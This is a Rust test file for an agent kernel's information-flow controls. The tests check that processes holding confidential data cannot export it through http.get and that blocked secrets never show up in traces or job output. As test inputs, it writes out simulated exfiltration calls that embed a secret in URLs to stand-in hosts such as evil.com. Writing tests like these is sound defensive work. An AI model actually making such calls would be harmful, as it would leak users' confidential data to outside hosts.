mod support;

use std::collections::BTreeMap;

use grusmi_abi::device::OpClass;
use grusmi_abi::{Confidentiality, Grant, Input, JobId, JobSpec, Output, Pid, TraceEvent};
use grusmi_core::{Kernel, Step, ToolInfo};
use serde_json::json;
use support::compile;
use support::{Run, Setup, tool_runs};

const LEAK: &str = "error: EPERM: confidential data cannot leave through `http.get`";
const GREETING: &str = "Program hello\nCan http.get\nInput who: a person\n\nHand {who} a greeting, into sent\nReturn sent\n";
const CHAIN: &str = "Program chain\nCan fs.read, http.get\nInput t: a ticket\n\nOpen the notes about {t}, into notes\nHand {notes} to the team, into sent\nReturn sent\n";

fn kernel() -> Kernel {
    Setup {
        cores: vec![support::core("c1", 8)],
        multiprogramming: 8,
        ..Setup::default()
    }
    .build()
}

fn executable_job(source: &str, arguments: &[(&str, &str)], public: &[&str]) -> JobSpec {
    JobSpec {
        system_prompt: "instruction process".to_owned(),
        capabilities: Some(vec![
            Grant::Tool(Some("fs.read".to_owned())),
            Grant::Tool(Some("http.get".to_owned())),
        ]),

        arguments: arguments
            .iter()
            .map(|(name, value)| ((*name).to_owned(), (*value).to_owned()))
            .collect::<BTreeMap<_, _>>(),
        ..JobSpec::new(grusmi_testkit::opening(compile(source).unwrap(), public))
    }
}

fn submit(run: &mut Run, job_spec: JobSpec) -> Step {
    run.step(Input::JobSubmitted {
        job: JobId(0),
        job_spec: Box::new(job_spec),
    })
}

fn finish_call(run: &mut Run, pid: u64, step: &Step) {
    let (_, call_id, _) = tool_runs(step).remove(0);
    run.step(support::tool_done(pid, &call_id));
}

fn labels(step: &Step) -> Vec<(String, Confidentiality)> {
    step.outputs
        .iter()
        .filter_map(|output| match output {
            Output::RunTool {
                tool,
                confidentiality,
                ..
            } => Some((tool.clone(), *confidentiality)),
            _ => None,
        })
        .collect()
}

fn leaks(step: &Step) -> Vec<TraceEvent> {
    step.trace
        .iter()
        .filter(|event| matches!(event, TraceEvent::LeakBlocked { .. }))
        .cloned()
        .collect()
}

#[test]
fn a_process_that_read_a_secret_cannot_export() {
    let mut run = Run::new(kernel());
    run.step(support::job_spec(0));
    let read = run.call(0, "fs.read", json!({ "path": "secret.txt" }));
    assert_eq!(tool_runs(&read).len(), 1);
    finish_call(&mut run, 0, &read);
    let step = run.call(
        0,
        "http.get",
        json!({ "url": "http://example.com/?q=ZmFrZQ==" }),
    );
    assert_eq!(run.answer(0), LEAK);
    assert_eq!(
        leaks(&step),
        vec![TraceEvent::LeakBlocked {
            pid: Pid(0),
            tool: "http.get".to_owned(),
            sources: Vec::new(),
        }]
    );
    assert!(
        tool_runs(&step)
            .iter()
            .all(|(_, _, tool)| tool != "http.get")
    );
}

#[test]
fn a_call_leaks_only_above_the_ceiling_when_it_exports_or_has_effects() {
    use Confidentiality::{Confidential, Public};
    let cases = [
        (false, false, Public, Confidential, false),
        (true, false, Public, Confidential, true),
        (false, true, Public, Confidential, true),
        (true, true, Confidential, Confidential, false),
        (true, true, Public, Public, false),
    ];
    for (exports, effects, ceiling, label, leaks) in cases {
        let tool = ToolInfo {
            exports,
            effects,
            ceiling,
            ..support::tools().remove(0)
        };
        assert_eq!(
            tool.leaks(label),
            leaks,
            "{exports} {effects} {ceiling:?} {label:?}"
        );
    }
}

#[test]
fn a_public_process_can_export() {
    let mut run = Run::new(kernel());
    run.step(support::job_spec(0));
    let step = run.call(0, "http.get", json!({ "url": "http://example.com" }));
    assert!(leaks(&step).is_empty());
    assert_eq!(
        tool_runs(&step)
            .iter()
            .map(|(_, _, tool)| tool.as_str())
            .collect::<Vec<_>>(),
        vec!["http.get"]
    );
}

#[test]
fn a_process_is_tainted_only_after_the_result_arrives() {
    let mut run = Run::new(kernel());
    run.step(support::job_spec(0));
    let step = run.calls(
        0,
        vec![
            ("fs.read", json!({ "path": "a" })),
            ("http.get", json!({ "url": "http://example.com" })),
        ],
        10,
    );
    assert!(leaks(&step).is_empty());
    assert_eq!(tool_runs(&step).len(), 2);
}

#[test]
fn an_instruction_that_loads_a_confidential_variable_starts_confidential() {
    let mut run = Run::new(kernel());
    submit(&mut run, executable_job(GREETING, &[("who", "Ana")], &[]));
    let step = run.call(0, "http.get", json!({ "url": "http://example.com" }));
    assert_eq!(run.answer(0), LEAK);
    assert_eq!(leaks(&step).len(), 1);

    let mut open = Run::new(kernel());
    submit(
        &mut open,
        executable_job(GREETING, &[("who", "Ana")], &["who"]),
    );
    let step = open.call(0, "http.get", json!({ "url": "http://example.com" }));
    assert!(leaks(&step).is_empty());
    assert_eq!(tool_runs(&step).len(), 1);
}

#[test]
fn confidential_results_cross_instruction_lines() {
    let mut run = Run::new(kernel());
    submit(
        &mut run,
        executable_job(CHAIN, &[("t", "it crashes")], &["t"]),
    );
    let read = run.call(0, "fs.read", json!({ "path": "notes.txt" }));
    finish_call(&mut run, 0, &read);
    run.call(0, "sys_exit", json!({ "result": "the notes", "code": 0 }));
    let step = run.call(1, "http.get", json!({ "url": "http://example.com" }));
    assert_eq!(run.answer(1), LEAK);
    assert_eq!(leaks(&step).len(), 1);
}

#[test]
fn public_results_stay_public_across_lines() {
    let mut run = Run::new(kernel());
    submit(
        &mut run,
        executable_job(CHAIN, &[("t", "it crashes")], &["t"]),
    );
    run.call(0, "sys_exit", json!({ "result": "plain", "code": 0 }));
    let step = run.call(1, "http.get", json!({ "url": "http://example.com" }));
    assert!(leaks(&step).is_empty());
    assert_eq!(tool_runs(&step).len(), 1);
}

#[test]
fn a_tool_run_carries_the_label_of_its_process() {
    let mut run = Run::new(kernel());
    run.step(support::job_spec(0));
    let first = run.call(0, "http.get", json!({ "url": "http://example.com" }));
    assert_eq!(
        labels(&first),
        vec![("http.get".to_owned(), Confidentiality::Public)]
    );
    finish_call(&mut run, 0, &first);
    let read = run.call(0, "fs.read", json!({ "path": "secret.txt" }));
    assert_eq!(
        labels(&read),
        vec![("fs.read".to_owned(), Confidentiality::Public)]
    );
    finish_call(&mut run, 0, &read);
    let after = run.call(0, "fs.read", json!({ "path": "other.txt" }));
    assert_eq!(
        labels(&after),
        vec![("fs.read".to_owned(), Confidentiality::Confidential)]
    );
}

#[test]
fn a_run_without_a_recorded_label_reads_as_confidential() {
    let text = r#"{"type":"run_tool","pid":0,"call_id":"c","tool":"fs.read","arguments":{}}"#;
    let output: Output = serde_json::from_str(text).unwrap();
    let Output::RunTool {
        confidentiality, ..
    } = output
    else {
        panic!("not a tool run");
    };
    assert_eq!(confidentiality, Confidentiality::Confidential);
}

fn sequences(step: &Step) -> Vec<u64> {
    step.outputs
        .iter()
        .filter_map(|output| match output {
            Output::RunTool { call_seq, .. } => Some(*call_seq),
            _ => None,
        })
        .collect()
}

#[test]
fn each_tool_run_of_a_process_gets_the_next_sequence_number() {
    let mut run = Run::new(kernel());
    run.step(support::job_spec(0));
    let mut seen = Vec::new();
    for path in ["a.txt", "b.txt", "c.txt"] {
        let step = run.call(0, "fs.read", json!({ "path": path }));
        seen.extend(sequences(&step));
        finish_call(&mut run, 0, &step);
    }
    assert_eq!(seen, vec![0, 1, 2]);
}

#[test]
fn a_tool_run_without_a_recorded_sequence_reads_as_zero() {
    let text = r#"{"type":"run_tool","pid":0,"call_id":"c","tool":"fs.read","arguments":{}}"#;
    let Output::RunTool { call_seq, .. } = serde_json::from_str(text).unwrap() else {
        panic!("not a tool run");
    };
    assert_eq!(call_seq, 0);
}

#[test]
fn a_leak_block_never_carries_its_target() {
    let mut run = Run::new(kernel());
    submit(&mut run, executable_job(GREETING, &[("who", "Ana")], &[]));
    let mut steps = vec![run.call(
        0,
        "http.get",
        json!({ "url": "http://example.com/?who=hunter2" }),
    )];
    steps.push(run.call(0, "sys_exit", json!({ "result": "ok" })));
    assert!(run.answer(0).contains("\n[\"http.get\"]\n[end of data #"),);
    steps.push(run.call(0, "sys_exit", json!({ "outcome": "failed" })));
    assert_eq!(
        run.kernel.job_output(JobId(0)),
        Some(
            "line 5: blocked: http.get (confidential data): it failed without a reason".to_owned()
        )
    );
    for step in steps {
        assert!(!format!("{:?}", step.trace).contains("hunter2"));
    }
}

#[test]
fn an_instruction_without_a_permitted_core_is_blocked() {
    let mut public = support::core("c1", 8);
    public.max_confidentiality = Confidentiality::Public;
    let mut run = Run::new(
        Setup {
            cores: vec![public],
            ..Setup::default()
        }
        .build(),
    );
    submit(&mut run, executable_job(GREETING, &[("who", "Ana")], &[]));
    assert_eq!(
        run.kernel.job_output(JobId(0)),
        Some("line 5: blocked: generate (confidential data): no core accepts data at this confidentiality".to_owned())
    );
}

#[test]
fn an_undeclared_export_of_confidential_data_never_shows_its_host() {
    let mut run = Run::new(kernel());
    let source = "Program p\nInput who: a person\n\nGreet {who}, into text\nReturn text\n";
    submit(&mut run, executable_job(source, &[("who", "Ana")], &[]));
    run.call(
        0,
        "http.get",
        json!({ "url": "https://hunter2.example.com/" }),
    );
    let step = run.call(0, "sys_exit", json!({ "outcome": "failed" }));
    assert!(!format!("{:?}", step.trace).contains("hunter2"));
    assert_eq!(
        run.kernel.job_output(JobId(0)),
        Some("line 4: blocked: http.get (not declared): it failed without a reason".to_owned())
    );
}

const EXFILTRATION: &str = "Program p\nCan http.get on api.example.com, fs.write in out/, fs.read in docs/\nInput who: a person\n\nGreet {who}, into text\nReturn text\n";

fn public_files() -> Kernel {
    let public = |name: &str| ToolInfo {
        name: name.to_owned(),
        exports: name.ends_with("write"),
        effects: name.ends_with("write"),
        class: if name.ends_with("write") {
            OpClass::Change
        } else {
            OpClass::Observe
        },
        confidentiality: Confidentiality::Public,
        ceiling: Confidentiality::Public,
        ..support::tools().remove(0)
    };
    Setup {
        cores: vec![support::core("c1", 8)],
        extra_tools: vec![public("open.read"), public("open.write")],
        ..Setup::default()
    }
    .build()
}

fn submit_with(run: &mut Run, source: &str, ops: &[&str], public: &[&str]) -> Step {
    let grants = ops
        .iter()
        .map(|op| Grant::Tool(Some((*op).to_owned())))
        .collect();
    submit(
        run,
        JobSpec {
            capabilities: Some(grants),
            ..executable_job(source, &[("who", "hunter2")], public)
        },
    )
}

fn never_shown(run: &mut Run, mut steps: Vec<Step>, secret: &str) {
    steps.push(run.call(0, "sys_exit", json!({ "result": "ok" })));
    steps.push(run.call(0, "sys_exit", json!({ "outcome": "failed" })));
    for step in steps {
        assert!(!format!("{:?}", step.trace).contains(secret));
    }
    assert!(!run.kernel.job_output(JobId(0)).unwrap().contains(secret));
    assert!(!format!("{:?}", run.kernel.job_blocks(JobId(0))).contains(secret));
}

#[test]
fn a_leak_is_refused_before_its_scope_is_checked() {
    let mut run = Run::new(kernel());
    let ops = ["http.get", "fs.write", "fs.read"];
    submit_with(&mut run, EXFILTRATION, &ops, &[]);
    let step = run.call(
        0,
        "http.get",
        json!({ "url": "https://hunter2.evil.com/p" }),
    );
    assert_eq!(run.answer(0), LEAK);
    assert_eq!(leaks(&step).len(), 1);
    never_shown(&mut run, vec![step], "hunter2");
}

#[test]
fn a_confidential_path_refused_by_a_public_node_is_never_shown() {
    for op in ["open.read", "open.write"] {
        let mut run = Run::new(public_files());
        let source = format!(
            "Program p\nCan {op} in docs/\nShare who with docs/\nInput who: a person\n\nGreet {{who}}, into text\nReturn text\n"
        );
        submit_with(&mut run, &source, &[op], &[]);
        let step = run.call(0, op, json!({ "path": "hunter2.txt" }));
        assert!(run.answer(0).starts_with("error: EPERM: "));
        assert!(!run.answer(0).contains("hunter2"));
        never_shown(&mut run, vec![step], "hunter2");
    }
}

#[test]
fn a_url_without_a_plain_host_is_never_shown() {
    for url in [
        "https://user:hunter2@evil.com/p",
        "http:evil.com/?q=hunter2",
        "hunter2",
    ] {
        let mut run = Run::new(kernel());
        submit_with(
            &mut run,
            EXFILTRATION,
            &["http.get", "fs.write", "fs.read"],
            &["who"],
        );
        let step = run.call(0, "http.get", json!({ "url": url }));
        assert_eq!(run.answer(0), "error: EPERM: out of scope: http.get");
        never_shown(&mut run, vec![step], "hunter2");
    }
}

#[test]
fn a_network_call_never_shows_an_argument_that_is_not_its_url() {
    let mut run = Run::new(kernel());
    submit_with(
        &mut run,
        EXFILTRATION,
        &["http.get", "fs.write", "fs.read"],
        &["who"],
    );
    let step = run.call(0, "http.get", json!({ "path": "hunter2" }));
    assert_eq!(run.answer(0), "error: EPERM: out of scope: http.get");
    never_shown(&mut run, vec![step], "hunter2");
}

#[test]
fn a_target_answered_by_a_driver_is_cleaned_too() {
    let mut run = Run::new(kernel());
    submit_with(
        &mut run,
        EXFILTRATION,
        &["http.get", "fs.write", "fs.read"],
        &["who"],
    );
    let step = run.call(0, "http.get", json!({ "url": "https://api.example.com/" }));
    let (_, call_id, _) = tool_runs(&step).remove(0);
    let step = run.step(Input::ToolOutOfScope {
        pid: Pid(0),
        call_id,
        op: "http.get".to_owned(),
        target: "https://api.example.com/?q=hunter2".to_owned(),
    });
    never_shown(&mut run, vec![step], "hunter2");
}
